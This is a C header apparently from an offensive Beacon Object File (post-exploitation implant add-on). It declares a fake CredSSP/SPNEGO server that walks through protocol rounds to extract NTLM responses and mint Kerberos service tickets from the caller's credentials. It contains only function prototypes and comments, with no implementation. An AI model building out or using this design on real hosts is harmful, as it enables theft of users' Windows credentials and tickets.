//dgb_server.h - Server-side CredSSP/SPNEGO handling for BOF
//handles TGT-REPLY building, AP-REP processing, and round dispatching
#ifndef DGB_SERVER_H
#define DGB_SERVER_H

#include "beacon.h"
#include "dgb_types.h"
#include "dgb_buffer.h"

//server Context (persists across rounds)
typedef struct _DG_SERVER_CTX {
    //credentials
    wchar_t realm[128];
    wchar_t user[128];
    wchar_t pass[256];

    //session key from AS-REP
    int sessionEtype;
    uint8_t sessionKey[32];
    uint32_t sessionKeyLen;

    //acceptor subkey (context key for GSS wrap/unwrap)
    int acceptorEtype;
    uint8_t acceptorSubkey[32];
    uint32_t acceptorSubkeyLen;

    //mIC context
    DGB_BUFFER mechlistDer;      // mechTypeList for MIC computation
    uint64_t seqNum;            // sequence number for MIC

    //tSSSP context handle (for NTLM extraction)
    ULONG_PTR tssspCtxHigh;

    //round tracking
    int currentRound;
} DGB_SERVER_CTX;

//server Initialization

//initialize server context with credentials
void DgbServerInit(
    DGB_SERVER_CTX* ctx,
    const wchar_t* realm,
    const wchar_t* user,
    const wchar_t* pass);

//clean up server context
void DgbServerFree(DGB_SERVER_CTX* ctx);

//round Handlers

//process round 1: KerbTgtRequest -> TGT-REPLY
//input: TSRequest with SPNEGO NegTokenInit containing KerbTgtRequest
//output: TSRequest with SPNEGO NegTokenResp containing TGT-REPLY
BOOL DgbServerRound1(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    DGB_BUFFER* output);

//process round 2: AP-REQ -> AP-REP
//input: TSRequest with SPNEGO NegTokenInit containing AP-REQ
//output: TSRequest with SPNEGO NegTokenResp containing AP-REP + MIC
BOOL DgbServerRound2(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    DGB_BUFFER* output);

//process round 3: PubKeyAuth validation
//input: TSRequest with PubKeyAuth + ClientNonce
//output: TSRequest with PubKeyAuth reply
BOOL DgbServerRound3(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    const DGB_BUFFER* certPubKey,
    DGB_BUFFER* output);

//process round 4: AuthInfo -> TSCredentials -> NTLM extraction
//input: TSRequest with AuthInfo
//ntlmv2: use the Lm20GetNtlm3ChallengeResponse call instead of v1
//userName: caller's identity for the request's UserName field (v2)
//output: v1 = 24-byte NT response; v2 = Ntlm3Response blob
BOOL DgbServerRound4(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    BOOL ntlmv2,
    const wchar_t* userName,
    DGB_BUFFER* ntResponseOut);

//process round 4 for kerbtgs mode: AuthInfo -> TSCredentials -> mint a
//service ticket (kirbi) for spn via the CredIso Kerberos interface.
//procDomain/procUser: the caller's identity for the authenticator.
//output: base64-encoded kirbi (DGB_BUFFER of ASCII)
BOOL DgbServerRound4Kerb(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    const wchar_t* spn,
    const wchar_t* tgsDomain,
    const wchar_t* procDomain,
    const wchar_t* procUser,
    DGB_BUFFER* kirbiB64Out);

//helper Functions

//extract SPNEGO token from TSRequest
BOOL DgbServerExtractSpnego(
    const DGB_BUFFER* tsRequest,
    DGB_BUFFER* spnegoOut);

//build TSRequest with SPNEGO NegTokens
BOOL DgbServerBuildTsRequestWithNego(
    const DGB_BUFFER* spnego,
    DGB_BUFFER* tsRequestOut);

//build TSRequest with PubKeyAuth only
BOOL DgbServerBuildTsRequestWithPubKey(
    const DGB_BUFFER* pubKeyAuth,
    DGB_BUFFER* tsRequestOut);

//build KERB_TGT_REPLY from AS-REP
BOOL DgbServerBuildTgtReply(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* asrepDer,
    const DGB_BUFFER* ticketDer,
    DGB_BUFFER* tgtReplyOut);

//compute SPNEGO MechListMIC (RFC 4121)
BOOL DgbServerComputeMic(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* mechlist,
    DGB_BUFFER* micOut);

//extract mechTypeList DER from round 1 SPNEGO
BOOL DgbServerExtractMechlist(
    const DGB_BUFFER* spnego,
    DGB_BUFFER* mechlistOut);

//wrap Kerberos message in GSS InitialContextToken
BOOL DgbServerWrapGssIct(
    const DGB_BUFFER* krbMsg,
    uint16_t tokId,           // 0x0401 for TGT-REP, 0x0200 for AP-REP (RFC 4121)
    BOOL useU2uOid,           //tRUE for KRB5-U2U OID
    DGB_BUFFER* gssOut);

//build SPNEGO NegTokenResp
BOOL DgbServerBuildNegTokenResp(
    int negResult,            // 0=accept_completed, 1=accept_incomplete
    const DGB_BUFFER* responseToken,    // may be NULL
    const DGB_BUFFER* mechListMic,      // may be NULL
    BOOL includeSupportedMech,
    DGB_BUFFER* spnegoOut);

#endif //dG_SERVER_H
